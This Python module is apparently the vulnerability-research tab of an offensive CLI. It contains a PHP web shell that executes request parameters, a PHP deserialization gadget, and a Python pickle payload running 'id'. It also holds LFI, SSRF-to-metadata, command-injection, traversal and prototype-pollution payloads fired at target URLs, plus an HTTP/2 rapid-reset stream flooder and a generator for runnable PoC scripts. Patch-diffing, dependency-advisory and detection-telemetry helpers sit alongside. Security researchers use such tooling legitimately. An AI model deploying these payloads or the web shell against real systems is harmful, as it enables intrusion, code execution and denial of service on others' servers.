"""VULN tab — vulnerability research and development.

PoC construction, lab reproduction, patch analysis, dependency advisories, and
the load engines that ship under the same tab. Every module produces a runnable
artifact or a measured result; none of them stops at a plan.
"""

import base64
import os
import random
import re
import struct
import sys
import time

import szn
from szn import (BOLD, CYAN, DIM, GREEN, GREY, PURPLE, RED, YELLOW, _parser,
                 log, register, style)
from modules.common import (CMDI, TRAVERSAL, USER_AGENTS, WINDOWS, ensure_state,
                            hostport, norm_url, now_stamp, print_table,
                            rand_token, req, report as _report, run, urllib,
                            read_json, read_text)

# Deferred: hashlib (~35 ms with _hashlib), socket and ssl (~50 ms together) are
# only touched by the tools that actually speak to a host.
hashlib = szn.lazy("hashlib")
json = szn.lazy("json")
socket = szn.lazy("socket")
ssl = szn.lazy("ssl")
subprocess = szn.lazy("subprocess")

SEC_KEYWORDS = (
    "auth", "permission", "privilege", "sanitiz", "escape", "validat", "verify",
    "checksum", "signature", "token", "csrf", "nonce", "memcpy", "strcpy", "strcat",
    "sprintf", "free(", "malloc", "alloc", "bounds", "overflow", "deserial",
    "eval(", "exec(", "system(", "popen", "shell", "sql", "quote", "encode", "decode",
    "path", "traversal", "upload", "redirect", "cors", "origin", "trust",
)


# ========================================================== php2shell =======

PHP_SHELL = """<?php
// SZN PHP2Shell — lab artifact. Put it only where you own the box.
$c = $_REQUEST['c'] ?? 'id';
header('Content-Type: text/plain');
echo shell_exec($c);
"""

PHP_GADGET = """<?php
// Deserialization gadget template: __destruct reaches a sink.
class SznGadget {
    public $cmd = 'id';
    public function __destruct() { system($this->cmd); }
}
echo serialize(new SznGadget());
"""


@register("php2shell", "vuln", "PHP vulnerability research: LFI, deser, juggling",
          "szn php2shell <url> --param file --mode lfi|deser|juggling|shell")
def cmd_php2shell(argv):
    p = _parser("php2shell", "Probe PHP sinks, or emit a lab artifact for the chosen class.")
    p.add_argument("url", nargs="?", default="")
    p.add_argument("--param", default="file")
    p.add_argument("--mode", choices=("lfi", "deser", "juggling", "shell", "gadget"),
                   default="lfi")
    p.add_argument("-o", "--out")
    p.add_argument("--timeout", type=float, default=10.0)
    a = p.parse_args(argv)

    if a.mode == "shell":
        path = a.out or "szn-shell.php"
        open(path, "w", encoding="utf-8", newline="\n").write(PHP_SHELL)
        print(style(f"  wrote {os.path.abspath(path)}", GREEN))
        return 0
    if a.mode == "gadget":
        path = a.out or "szn-gadget.php"
        open(path, "w", encoding="utf-8", newline="\n").write(PHP_GADGET)
        print(style(f"  wrote {os.path.abspath(path)}", GREEN))
        return 0
    if not a.url:
        log("err", "a target url is required for lfi/deser/juggling")
        return 2

    url = norm_url(a.url)
    parts = urllib.parse.urlsplit(url)
    query = urllib.parse.parse_qsl(parts.query, keep_blank_values=True)

    def inject(value: str) -> str:
        q = [(k, value if k == a.param else v) for k, v in query]
        if not any(k == a.param for k, _ in q):
            q.append((a.param, value))
        return urllib.parse.urlunsplit((parts.scheme, parts.netloc, parts.path,
                                        urllib.parse.urlencode(q), ""))

    rows = []
    if a.mode == "lfi":
        probes = (
            ("wrapper", "php://filter/convert.base64-encode/resource=index.php"),
            ("wrapper-abs", "php://filter/convert.base64-encode/resource=/etc/passwd"),
            ("data", "data://text/plain;base64,PD9waHAgZWNobyAnU1pOLUxGSSc7Pz4="),
            ("input", "php://input"),
            ("log", "../../../../var/log/apache2/access.log"),
            ("proc", "/proc/self/environ"),
            ("passwd", "../../../../etc/passwd"),
            ("winini", "..\\..\\..\\..\\windows\\win.ini"),
        )
        for label, value in probes:
            r = req(inject(value), timeout=a.timeout)
            body = r.text
            evidence = ""
            if re.fullmatch(r"[A-Za-z0-9+/=\s]{40,}", body.strip() or " "):
                evidence = "base64 body"
            elif "root:x:0:0" in body:
                evidence = "passwd content"
            elif "[extensions]" in body:
                evidence = "win.ini content"
            elif "SZN-LFI" in body:
                evidence = "data wrapper executed"
            elif r.status == 500 and "php" in body.lower():
                evidence = "php error"
            if evidence:
                rows.append((label, value[:40], str(r.status), evidence))
    elif a.mode == "deser":
        payloads = (
            ("stdClass", 'O:8:"stdClass":1:{s:3:"cmd";s:2:"id";}'),
            ("gadget", 'O:9:"SznGadget":1:{s:3:"cmd";s:2:"id";}'),
            ("array", 'a:1:{i:0;O:8:"stdClass":0:{}}'),
        )
        for label, payload in payloads:
            r = req(inject(payload), timeout=a.timeout)
            note = ""
            if re.search(r"(unserialize\(\)|__PHP_Incomplete_Class|Object of class)", r.text):
                note = "deserialization reached"
            if "uid=" in r.text:
                note = "command executed"
            rows.append((label, payload[:36], str(r.status), note or "no signal"))
    else:
        juggles = ("0", "0e123456789", "0e999999999", "1", "00", "0.0", " ", "[]", "true")
        base = req(url, timeout=a.timeout)
        for value in juggles:
            r = req(inject(value), timeout=a.timeout)
            note = "same" if r.size() == base.size() else f"delta {r.size() - base.size()}"
            rows.append(("juggling", value, str(r.status), note))

    print(style(f"  {a.mode} probes against {a.param} on {url}", PURPLE))
    _report("results", rows, ("probe", "payload", "status", "evidence"))
    return 0


# =========================================== node2shell / react2shell =======

POLLUTION_PAYLOADS = (
    ("proto", {"__proto__": {"sznPolluted": "yes"}}),
    ("constructor", {"constructor": {"prototype": {"sznPolluted": "yes"}}}),
    ("nested", {"a": {"__proto__": {"sznPolluted": "yes"}}}),
    ("json-array", [{"__proto__": {"sznPolluted": "yes"}}]),
)


@register("node2shell", "vuln", "Node.js research: prototype pollution to sink",
          "szn node2shell <url> [--path /api/x] [--gadget]")
def cmd_node2shell(argv):
    p = _parser("node2shell", "Probe JSON merge sinks for prototype pollution, and emit a gadget.")
    p.add_argument("url", nargs="?", default="")
    p.add_argument("--path", default="/")
    p.add_argument("--gadget", action="store_true", help="print the RCE gadget chain")
    p.add_argument("--timeout", type=float, default=10.0)
    a = p.parse_args(argv)

    gadget = ("// Node prototype-pollution gadget: pollute Object.prototype, then reach a sink\n"
              "const payload = JSON.parse('{\"__proto__\":{\"shell\":\"node\",\"NODE_OPTIONS\":\"--require /proc/self/environ\"}}');\n"
              "// child_process.spawn/exec inherit polluted options when the merge is naive.\n")
    if a.gadget:
        print(style("  gadget chain:", PURPLE))
        print(gadget)
        return 0
    if not a.url:
        log("err", "target url required (or pass --gadget)")
        return 2

    url = norm_url(a.url).rstrip("/") + a.path
    rows = []
    for label, body in POLLUTION_PAYLOADS:
        r = req(url, "POST", json.dumps(body),
                {"Content-Type": "application/json", "Accept": "application/json"},
                timeout=a.timeout)
        evidence = ""
        if "sznPolluted" in r.text:
            evidence = "marker reflected"
        elif r.status in (500, 502) and re.search(r"(TypeError|prototype|merge)", r.text):
            evidence = "stack trace"
        rows.append((label, str(r.status), f"{r.size()} B", evidence or "no signal"))
    _report("pollution probes", rows, ("vector", "status", "size", "evidence"))
    return 0


@register("react2shell", "vuln", "React Server Components research (RSC action surface)",
          "szn react2shell <url> [--action-id ID]")
def cmd_react2shell(argv):
    p = _parser("react2shell", "Detect the RSC action surface and probe the deserialization path.")
    p.add_argument("url")
    p.add_argument("--action-id", help="Next-Action id seen in the client bundle")
    p.add_argument("--timeout", type=float, default=10.0)
    a = p.parse_args(argv)
    url = norm_url(a.url)
    page = req(url, timeout=a.timeout)
    rsc = ("self.__next_f" in page.text or "__next_f.push" in page.text
           or "/_next/static/" in page.text)
    actions = sorted(set(re.findall(r'"([0-9a-f]{40,})"\s*[,:]', page.text)))[:5]
    print(style(f"  rsc surface {'present' if rsc else 'not detected'}  "
                f"status {page.status}  {page.size()} B", PURPLE))
    if actions:
        print(style("  action ids in bundle: " + ", ".join(actions[:3]), DIM, GREY))

    action = a.action_id or (actions[0] if actions else None)
    rows = []
    if action:
        payload = json.dumps(["$@1", {"0": {"json": {"cmd": "id"}}, "1": "$undefined"}])
        r = req(url, "POST", payload,
                {"Content-Type": "text/plain;charset=UTF-8", "Next-Action": action,
                 "Accept": "text/x-component"}, timeout=a.timeout)
        evidence = ""
        if "uid=" in r.text or re.search(r"root:x:0:0", r.text):
            evidence = "command output"
        elif r.status >= 500:
            evidence = "server error on action"
        elif r.size():
            evidence = "action answered"
        rows.append(("action probe", action[:16], str(r.status), evidence or "no signal"))
    else:
        rows.append(("action probe", "-", "-", "no action id; pass --action-id"))

    headers = ("Next-Action", "RSC", "Next-Router-State-Tree", "Next-Router-Prefetch")
    hdr_rows = []
    for header in headers:
        r = req(url, "GET", headers={header: "1"}, timeout=a.timeout)
        hdr_rows.append((header, str(r.status), f"{r.size()} B",
                         "accepted" if r.status < 400 else "rejected"))
    _report("rsc probes", rows, ("probe", "action", "status", "evidence"))
    _report("rsc headers", hdr_rows, ("header", "status", "size", "verdict"))
    print(style("  a 500 from the action path is a lead, not a finding — the deserialization "
                "proof needs controlled output", DIM, GREY))
    return 0


# ========================================================= http2shell ======

H2_PREFACE = b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"


def _h2_frame(kind: int, flags: int, stream: int, payload: bytes = b"") -> bytes:
    return struct.pack(">I", len(payload))[1:] + bytes([kind, flags]) + \
        struct.pack(">I", stream & 0x7FFFFFFF) + payload


def _h2_headers(host: str, path: str) -> bytes:
    # indexed static-table entries + one literal :authority (never indexed)
    block = b"\x82"                      # :method GET
    block += b"\x86"                     # :scheme http (probe upgrades over cleartext)
    block += b"\x84"                     # :path /
    block += b"\x41" + bytes([len(host)]) + host.encode()
    return _h2_frame(0x1, 0x5, 1, block)


@register("http2shell", "vuln", "HTTP/2 research: rapid reset and framing behaviour",
          "szn http2shell <url> [--reset 100] [--tls]")
def cmd_http2shell(argv):
    p = _parser("http2shell", "Open h2 streams and reset them immediately, to measure the edge.")
    p.add_argument("url")
    p.add_argument("--reset", type=int, default=100)
    p.add_argument("--timeout", type=float, default=10.0)
    a = p.parse_args(argv)
    url = norm_url(a.url)
    host, port, tls = hostport(url)
    path = urllib.parse.urlsplit(url).path or "/"

    ctx = ssl.create_default_context()
    ctx.set_alpn_protocols(["h2"])
    try:
        sock = socket.create_connection((host, port), a.timeout)
        if tls:
            sock = ctx.wrap_socket(sock, server_hostname=host)
        negotiated = sock.selected_alpn_protocol() if tls else "h2c"
        sock.sendall(H2_PREFACE)
        sock.sendall(_h2_frame(0x4, 0, 0))          # SETTINGS
        sock.sendall(_h2_frame(0x4, 0x1, 0))        # SETTINGS ACK
        sock.sendall(_h2_headers(host, path))
        sock.settimeout(2)
        try:
            first = sock.recv(65535)
        except socket.timeout:
            first = b""
        started = time.perf_counter()
        sent = 0
        for i in range(a.reset):
            stream = 3 + i * 2
            sock.sendall(_h2_frame(0x1, 0x5, stream,
                                   b"\x82\x86\x84\x41" + bytes([len(host)]) + host.encode()))
            sock.sendall(_h2_frame(0x3, 0x0, stream, struct.pack(">I", 0x8)))  # CANCEL
            sent += 1
        elapsed = time.perf_counter() - started
        sock.settimeout(3)
        replies = 0
        try:
            while True:
                chunk = sock.recv(65535)
                if not chunk:
                    break
                replies += 1
        except socket.timeout:
            pass
        sock.close()
        print(style(f"  alpn     {negotiated}", PURPLE))
        print(style(f"  preface  {len(first)} B reply to the first stream", DIM, GREY))
        print(style(f"  {sent} HEADERS+RST_STREAM pairs in {elapsed:.2f}s "
                    f"({sent / max(elapsed, 1e-9):.0f}/s), {replies} read(s) after", PURPLE))
        if elapsed < 0.5 and sent > 50:
            print(style("  reset rate is high — this is the shape CVE-2023-44487 abuses; "
                        "a mitigated edge throttles or GOAWAYs", YELLOW))
    except Exception as exc:
        log("err", f"h2 probe failed: {exc}")
        return 1
    return 0


# ========================================================= pocbuilder ======

POC_TEMPLATE = '''#!/usr/bin/env python3
"""{title}

Generated by szn pocbuilder. Target: {target}
Class: {klass}
"""
import sys
import urllib.parse
import urllib.request

TARGET = "{target}"
PARAM = "{param}"
PAYLOAD = {payload!r}
MARKER = "{marker}"


def main() -> int:
    query = urllib.parse.parse_qsl(urllib.parse.urlsplit(TARGET).query, keep_blank_values=True)
    query = [(k, PAYLOAD if k == PARAM else v) for k, v in query]
    if not any(k == PARAM for k, _ in query):
        query.append((PARAM, PAYLOAD))
    url = urllib.parse.urlunsplit((*urllib.parse.urlsplit(TARGET)[:3],
                                   urllib.parse.urlencode(query), ""))
    print("[*] " + url)
    with urllib.request.urlopen(url, timeout=15) as resp:
        body = resp.read().decode("utf-8", "replace")
        print("[*] status", resp.status, "len", len(body))
    if MARKER in body:
        print("[+] marker present — vulnerability confirmed")
        return 0
    print("[-] marker absent — not confirmed")
    return 1


if __name__ == "__main__":
    sys.exit(main())
'''


@register("pocbuilder", "vuln", "build a vulnerability demonstration",
          "szn pocbuilder <target> --class sqli --param id [-o poc.py]")
def cmd_pocbuilder(argv):
    p = _parser("pocbuilder", "Emit a runnable Python PoC with the target and payload baked in.")
    p.add_argument("target")
    p.add_argument("--class", dest="klass", default="sqli",
                   choices=("sqli", "xss", "ssrf", "lfi", "cmdi", "traversal", "custom"))
    p.add_argument("--param", default="id")
    p.add_argument("--payload")
    p.add_argument("--marker", default="root:x:0:0")
    p.add_argument("-o", "--out")
    a = p.parse_args(argv)

    defaults = {
        "sqli": "1' AND '1'='1", "xss": "<script>alert(1)</script>",
        "ssrf": "http://169.254.169.254/latest/meta-data/",
        "lfi": "php://filter/convert.base64-encode/resource=index.php",
        "cmdi": ";id", "traversal": "../../../../etc/passwd", "custom": "PAYLOAD",
    }
    marker_default = {
        "xss": "<script>alert(1)</script>", "ssrf": "ami-id", "cmdi": "uid=",
        "traversal": "root:x:0:0", "lfi": "PD9waHA", "sqli": "SQL",
    }
    payload = a.payload or defaults[a.klass]
    marker = a.marker if a.marker != "root:x:0:0" else marker_default.get(a.klass, a.marker)
    out = a.out or f"poc_{a.klass}_{now_stamp()}.py"
    body = POC_TEMPLATE.format(title=f"{a.klass} PoC", target=norm_url(a.target),
                               klass=a.klass, param=a.param, payload=payload, marker=marker)
    with open(out, "w", encoding="utf-8", newline="\n") as fh:
        fh.write(body)
    print(style(f"  wrote {os.path.abspath(out)}", GREEN))
    print(style(f"  class {a.klass}  param {a.param}  marker {marker!r}", DIM, GREY))
    return 0


# ========================================================== reproduce ======

def _parse_raw_request(text: str) -> tuple[str, str, str, dict, bytes]:
    lines = text.replace("\r\n", "\n").split("\n")
    method, path, _proto = (lines[0].split(" ") + ["", "", ""])[:3]
    headers = {}
    i = 1
    while i < len(lines) and lines[i].strip():
        key, _, value = lines[i].partition(":")
        headers[key.strip()] = value.strip()
        i += 1
    body = "\n".join(lines[i + 1:]).encode()
    host = headers.get("Host", "")
    scheme = "https" if host.endswith(":443") else "http"
    url = f"{scheme}://{host}{path}"
    return method or "GET", url, path, headers, body


@register("reproduce", "vuln", "reproduce a recorded request against a lab target",
          "szn reproduce <request.txt> [--marker text] [-n 1]")
def cmd_reproduce(argv):
    p = _parser("reproduce", "Replay a raw HTTP request and assert the expected marker.")
    p.add_argument("request")
    p.add_argument("--marker")
    p.add_argument("-n", "--count", type=int, default=1)
    p.add_argument("--timeout", type=float, default=15.0)
    a = p.parse_args(argv)
    if not os.path.isfile(a.request):
        log("err", f"no such file: {a.request}")
        return 1
    method, url, _path, headers, body = _parse_raw_request(read_text(a.request))
    headers.pop("Content-Length", None)
    headers.pop("Host", None)
    print(style(f"  {method} {url}  {len(body)} B body", PURPLE))
    hits = 0
    for i in range(a.count):
        r = req(url, method, body or None, headers, timeout=a.timeout)
        mark = ""
        if a.marker:
            mark = "marker" if a.marker in r.text else "no marker"
        print(f"  {i + 1:>3}  {r.status or r.error}  {r.size()} B  {r.elapsed * 1000:.0f} ms  {mark}")
        if a.marker and a.marker in r.text:
            hits += 1
    if a.marker:
        print(style(f"  {hits}/{a.count} reproduced the marker", GREEN if hits == a.count else YELLOW))
    return 0


# ========================================================== patchdiff ======

@register("patchdiff", "vuln", "identify security-relevant code changes",
          "szn patchdiff <old> <new> [--context 2]")
def cmd_patchdiff(argv):
    p = _parser("patchdiff", "Unified diff with security keywords ranked first.")
    p.add_argument("old")
    p.add_argument("new")
    p.add_argument("--context", type=int, default=2)
    a = p.parse_args(argv)
    if not (os.path.isfile(a.old) and os.path.isfile(a.new)):
        log("err", "both paths must be files")
        return 1
    import difflib
    old = read_text(a.old).splitlines()
    new = read_text(a.new).splitlines()
    diff = list(difflib.unified_diff(old, new, fromfile=a.old, tofile=a.new,
                                     n=a.context, lineterm=""))
    hunks = []
    current = []
    for line in diff:
        if line.startswith("@@"):
            if current:
                hunks.append(current)
            current = [line]
        elif current:
            current.append(line)
    if current:
        hunks.append(current)

    ranked = []
    for hunk in hunks:
        text = "\n".join(hunk).lower()
        score = sum(1 for k in SEC_KEYWORDS if k in text)
        ranked.append((score, hunk))
    ranked.sort(key=lambda item: -item[0])
    for score, hunk in ranked:
        tag = style(f"[security score {score}]", RED if score else GREY)
        print(f"  {tag} {hunk[0]}")
        for line in hunk[1:]:
            colour = GREEN if line.startswith("+") else RED if line.startswith("-") else GREY
            print("  " + style(line, colour))
        print()
    print(style(f"  {len(hunks)} hunk(s), {sum(1 for s, _ in ranked if s)} touching a "
                "security-relevant keyword", DIM, GREY))
    return 0


# =============================================================== deps ======

ADVISORIES = {
    "lodash": [("4.17.21", "prototype pollution / command injection (CVE-2021-23337)")],
    "express": [("4.19.2", "open redirect / XSS in res.redirect (CVE-2024-29041)")],
    "next": [("14.2.10", "RSC/server-action issues through 14.2.x")],
    "react": [("18.3.1", "server-component deserialization fixes")],
    "django": [("4.2.14", "DoS and SQL injection fixes (CVE-2024-38875)")],
    "flask": [("2.3.2", "debugger pin / multipart DoS fixes")],
    "pyyaml": [("5.4", "arbitrary code execution via full_load (CVE-2020-14343)")],
    "requests": [("2.31.0", "proxy-authorization leak (CVE-2023-32681)")],
    "urllib3": [("2.2.2", "proxy header leak / DoS fixes")],
    "log4j-core": [("2.17.1", "JNDI lookup RCE (CVE-2021-44228)")],
    "spring-core": [("5.3.18", "Spring4Shell class-loader exposure (CVE-2022-22965)")],
    "axios": [("1.6.0", "SSRF / credential leak fixes")],
    "jsonwebtoken": [("9.0.0", "algorithm confusion / verify bypass")],
    "pillow": [("10.3.0", "buffer overflow fixes")],
}


def _ver_tuple(text: str) -> tuple:
    nums = re.findall(r"\d+", text)
    return tuple(int(n) for n in nums[:4]) or (0,)


def _parse_manifest(path: str) -> list[tuple[str, str]]:
    name = os.path.basename(path).lower()
    deps = []
    if name.endswith(".json"):
        data = json.load(open(path, encoding="utf-8"))
        for section in ("dependencies", "devDependencies", "peerDependencies"):
            for dep, ver in (data.get(section) or {}).items():
                deps.append((dep, str(ver).lstrip("^~>=< ")))
    elif name.startswith("requirements") or name.endswith(".txt"):
        for line in open(path, encoding="utf-8", errors="replace"):
            line = line.split("#")[0].strip()
            if not line or line.startswith("-"):
                continue
            match = re.match(r"([A-Za-z0-9_.\-]+)\s*(?:==|>=|~=)\s*([\w.\-]+)", line)
            if match:
                deps.append((match.group(1).lower(), match.group(2)))
    elif name == "go.mod":
        for match in re.finditer(r"^\s*([\w./\-]+)\s+v([\d.]+)", open(path, encoding="utf-8").read(), re.M):
            deps.append((match.group(1).split("/")[-1], match.group(2)))
    return deps


@register("deps", "vuln", "test dependency versions against advisories",
          "szn deps <requirements.txt|package.json|go.mod> [--osv]")
def cmd_deps(argv):
    p = _parser("deps", "Compare pinned versions against a local advisory table, optionally OSV.")
    p.add_argument("manifest")
    p.add_argument("--osv", action="store_true", help="also query api.osv.dev")
    p.add_argument("--ecosystem", default="PyPI")
    a = p.parse_args(argv)
    if not os.path.isfile(a.manifest):
        log("err", f"no such manifest: {a.manifest}")
        return 1
    deps = _parse_manifest(a.manifest)
    print(style(f"  {len(deps)} dependency pin(s) from {a.manifest}", PURPLE))
    rows = []
    for name, version in deps:
        for fixed, note in ADVISORIES.get(name.lower(), ()):
            if _ver_tuple(version) < _ver_tuple(fixed):
                rows.append((name, version, fixed, note[:60]))
        if a.osv:
            r = req("https://api.osv.dev/v1/query", "POST",
                    json.dumps({"package": {"name": name, "ecosystem": a.ecosystem},
                                "version": version}),
                    {"Content-Type": "application/json"}, timeout=15)
            try:
                for vuln in (json.loads(r.text).get("vulns") or [])[:3]:
                    rows.append((name, version, "osv",
                                 (vuln.get("id", "?") + " " + (vuln.get("summary") or ""))[:60]))
            except Exception:
                pass
    _report("vulnerable pins", rows, ("package", "pinned", "fixed", "advisory"))
    if not rows:
        print(style("  no advisory hit for these pins", GREEN))
    return 0


# =============================================================== deser =====


@register("deser", "vuln", "assess unsafe deserialization",
          "szn deser <url> --param data [--lang php|python|java|dotnet]")
def cmd_deser(argv):
    p = _parser("deser", "Send serialized payloads and read the deserializer's error surface.")
    p.add_argument("url")
    p.add_argument("--param", default="data")
    p.add_argument("--lang", choices=("php", "python", "java", "dotnet"), default="php")
    p.add_argument("--timeout", type=float, default=12.0)
    a = p.parse_args(argv)

    if a.lang == "php":
        payloads = (('O:8:"stdClass":0:{}', "valid php object"),
                    ('O:9:"SznGadget":1:{s:3:"cmd";s:2:"id";}', "gadget"),
                    ('a:2:{i:0;s:1:"a";i:1;O:8:"stdClass":0:{}}', "nested"))
    elif a.lang == "python":
        payloads = ((base64.b64encode(b"cos\nsystem\n(S'id'\ntR.").decode(), "pickle system"),
                    (base64.b64encode(b"(dp0\nS'x'\np1\nI1\ns.").decode(), "pickle dict"))
    elif a.lang == "java":
        payloads = (("aced0005" + "73720011", "java stream magic"),
                    ("rO0ABXNyAAk", "java base64 stream"))
    else:
        payloads = (("0001000000ffffffff", ".NET BinaryFormatter magic"),
                    ("AAEAAAD/////", ".NET base64 stream"))

    url = norm_url(a.url)
    rows = []
    for payload, label in payloads:
        sep = "&" if "?" in url else "?"
        r = req(f"{url}{sep}{a.param}={urllib.parse.quote(payload)}", timeout=a.timeout)
        evidence = ""
        if re.search(r"(unserialize|ObjectInputStream|InvalidClass|pickle|"
                     r"BinaryFormatter|__PHP_Incomplete_Class)", r.text, re.I):
            evidence = "deserializer error"
        if r.status >= 500:
            evidence = evidence or "500"
        rows.append((label, payload[:26], str(r.status), evidence or "no signal"))
    _report("payloads", rows, ("label", "payload", "status", "evidence"))
    return 0


# ================================================== cmdi / traversal =======

OUT_MARKERS = ("uid=", "gid=", "root:", "nt authority", "volume serial number",
               "windows ip configuration", "szn-cmdi")


@register("cmdi", "vuln", "validate command injection exposure",
          "szn cmdi <url> [--param cmd] [--delay 3]")
def cmd_cmdi(argv):
    p = _parser("cmdi", "Separator and substitution matrix with output and timing markers.")
    p.add_argument("url")
    p.add_argument("--param", default="cmd")
    p.add_argument("--delay", type=int, default=3)
    p.add_argument("--timeout", type=float, default=12.0)
    a = p.parse_args(argv)
    url = norm_url(a.url)
    base = req(url, timeout=a.timeout)
    rows = []
    for payload in CMDI:
        sep = "&" if "?" in url else "?"
        r = req(f"{url}{sep}{a.param}={urllib.parse.quote(payload)}", timeout=a.timeout)
        evidence = ""
        for marker in OUT_MARKERS:
            if marker in r.text.lower():
                evidence = f"output marker {marker!r}"
                break
        if not evidence and r.elapsed > base.elapsed + max(2.0, a.delay * 0.7):
            evidence = f"+{r.elapsed - base.elapsed:.1f}s"
        rows.append((payload[:20], str(r.status), f"{r.size()} B", evidence or "-"))
    _report("injection matrix", rows, ("payload", "status", "size", "evidence"))
    hits = [r for r in rows if r[3] != "-"]
    print(style(f"  {len(hits)}/{len(rows)} payloads produced output or delay", DIM, GREY))
    return 0


@register("traversal", "vuln", "validate file path handling",
          "szn traversal <url> [--param file] [--os linux|windows]")
def cmd_traversal(argv):
    p = _parser("traversal", "Encoding and separator matrix against a file parameter.")
    p.add_argument("url")
    p.add_argument("--param", default="file")
    p.add_argument("--os", dest="target_os", choices=("linux", "windows", "both"), default="both")
    p.add_argument("--timeout", type=float, default=12.0)
    a = p.parse_args(argv)
    url = norm_url(a.url)
    payloads = list(TRAVERSAL)
    if a.target_os == "linux":
        payloads = [p for p in payloads if "win.ini" not in p and "boot.ini" not in p]
    elif a.target_os == "windows":
        payloads = [p for p in payloads if "passwd" not in p]
    rows = []
    for payload in payloads:
        sep = "&" if "?" in url else "?"
        r = req(f"{url}{sep}{a.param}={urllib.parse.quote(payload, safe='')}", timeout=a.timeout)
        evidence = ""
        if "root:x:0:0" in r.text:
            evidence = "/etc/passwd"
        elif "[extensions]" in r.text or "[fonts]" in r.text:
            evidence = "win.ini"
        elif "[boot loader]" in r.text:
            evidence = "boot.ini"
        rows.append((payload[:34], str(r.status), f"{r.size()} B", evidence or "-"))
    _report("traversal matrix", rows, ("payload", "status", "size", "evidence"))
    return 0


# ============================================================= sandbox =====


@register("sandbox", "vuln", "execute a PoC, optionally under limits",
          "szn sandbox -- <command...> [--timeout 20] [--mem 512]")
def cmd_sandbox(argv):
    p = _parser("sandbox",
                "Run a command in a scratch cwd. --timeout 0 and --mem 0 mean no cap at all.")
    p.add_argument("cmd", nargs="+")
    p.add_argument("--timeout", type=float, default=0.0, help="0 = run until the process exits")
    p.add_argument("--mem", "--memory", dest="mem", type=int, default=0,
                   help="memory cap in MB (Windows job object); 0 = none")
    p.add_argument("--cwd", help="run here instead of a scratch dir")
    p.add_argument("--keep", action="store_true", help="keep the scratch dir")
    a = p.parse_args(argv)

    scratch = a.cwd or os.path.join(ensure_state("sandbox"), now_stamp())
    os.makedirs(scratch, exist_ok=True)
    started = time.perf_counter()
    proc = subprocess.Popen(a.cmd, cwd=scratch, stdout=subprocess.PIPE,
                            stderr=subprocess.STDOUT, text=True, errors="replace")
    capped = False
    if WINDOWS and a.mem:
        try:
            import ctypes
            from ctypes import wintypes as wt
            job = ctypes.WinDLL("kernel32").CreateJobObjectW(None, None)
            class Basic(ctypes.Structure):
                _fields_ = [("PerProcessUserTimeLimit", ctypes.c_int64),
                            ("PerJobUserTimeLimit", ctypes.c_int64),
                            ("LimitFlags", wt.DWORD),
                            ("MinimumWorkingSetSize", ctypes.c_size_t),
                            ("MaximumWorkingSetSize", ctypes.c_size_t),
                            ("ActiveProcessLimit", wt.DWORD),
                            ("Affinity", ctypes.c_size_t),
                            ("PriorityClass", wt.DWORD),
                            ("SchedulingClass", wt.DWORD)]
            class Io(ctypes.Structure):
                _fields_ = [("ReadOperationCount", ctypes.c_uint64),
                            ("WriteOperationCount", ctypes.c_uint64),
                            ("OtherOperationCount", ctypes.c_uint64),
                            ("ReadTransferCount", ctypes.c_uint64),
                            ("WriteTransferCount", ctypes.c_uint64),
                            ("OtherTransferCount", ctypes.c_uint64)]
            class Extended(ctypes.Structure):
                _fields_ = [("BasicLimitInformation", Basic), ("IoInfo", Io),
                            ("ProcessMemoryLimit", ctypes.c_size_t),
                            ("JobMemoryLimit", ctypes.c_size_t),
                            ("PeakProcessMemoryUsed", ctypes.c_size_t),
                            ("PeakJobMemoryUsed", ctypes.c_size_t)]
            info = Extended()
            info.BasicLimitInformation.LimitFlags = 0x100 | 0x200  # process + job memory
            info.ProcessMemoryLimit = a.mem * 1024 * 1024
            info.JobMemoryLimit = a.mem * 1024 * 1024
            ctypes.WinDLL("kernel32").SetInformationJobObject(
                job, 9, ctypes.byref(info), ctypes.sizeof(info))
            ctypes.WinDLL("kernel32").AssignProcessToJobObject(job, int(proc._handle))
            capped = True
        except Exception:
            capped = False

    try:
        out, _ = proc.communicate(timeout=a.timeout or None)
        code = proc.returncode
    except subprocess.TimeoutExpired:
        proc.kill()
        out, _ = proc.communicate()
        code = 124
    elapsed = time.perf_counter() - started
    print(style(f"  cwd      {scratch}", DIM, GREY))
    print(style(f"  exit     {code}   {elapsed:.2f}s   memcap {a.mem or 'off'} MB"
                f"{' (job object)' if capped else ''}", PURPLE))
    print(style("  ── output " + "─" * 40, GREY))
    for line in (out or "").splitlines()[:200]:
        print("  " + line)
    if not a.keep and not a.cwd:
        try:
            import shutil
            shutil.rmtree(scratch, ignore_errors=True)
        except Exception:
            pass
    return 0


# ============================================================= regress =====


@register("regress", "vuln", "verify vulnerability fixes with a case manifest",
          "szn regress <cases.json>")
def cmd_regress(argv):
    p = _parser("regress", "Run each case and compare exit code and expected output.")
    p.add_argument("manifest")
    a = p.parse_args(argv)
    if not os.path.isfile(a.manifest):
        log("err", f"no such manifest: {a.manifest}")
        return 1
    cases = read_json(a.manifest, [])
    if not isinstance(cases, list):
        log("err", f"{a.manifest} is not a list of cases")
        return 1
    rows = []
    failed = 0
    for case in cases:
        code, out = run(case["cmd"], timeout=case.get("timeout", 30))
        expect_code = case.get("expect_exit", 0)
        marker = case.get("expect_stdout")
        ok = code == expect_code and (marker is None or marker in out)
        if not ok:
            failed += 1
        rows.append((case.get("name", "case"), "PASS" if ok else "FAIL",
                     str(code), str(expect_code), (marker or "-")[:24]))
    _report("cases", rows, ("case", "result", "exit", "expect", "marker"))
    print(style(f"  {len(cases) - failed}/{len(cases)} passing",
                GREEN if not failed else RED))
    return 1 if failed else 0


# ========================================================= detect2shell ===

TELEMETRY = {
    "process-injection": ("Sysmon 8/10 (CreateRemoteThread, ProcessAccess) · ETW "
                          "Microsoft-Windows-Kernel-Process · Defender AMSI"),
    "persistence-runkey": ("Sysmon 13 (RegistryEvent SetValue) · ETW "
                           "Microsoft-Windows-Registry"),
    "persistence-task": ("Security 4698 · Sysmon 1 (schtasks.exe parent) · "
                         "Microsoft-Windows-TaskScheduler/Operational 106"),
    "persistence-service": ("Security 7045 · Sysmon 13 (Services key) · "
                            "System 7040 (start type change)"),
    "credential-access": ("Sysmon 10 (lsass handle) · Security 4656 · "
                          "Microsoft-Windows-Security-Auditing 4663"),
    "lateral-smb": ("Security 4624 type 3 · Sysmon 3 (network connect) · "
                    "Microsoft-Windows-SMBClient/Connectivity"),
    "defense-evasion-amsi": ("AMSI provider ETW · Defender AMSI events · "
                             "Sysmon 1 on powershell with -enc"),
    "defense-evasion-etw": ("ETW session enumeration (logman) · missing provider "
                            "heartbeats · Sysmon 1 on logman/wevtutil"),
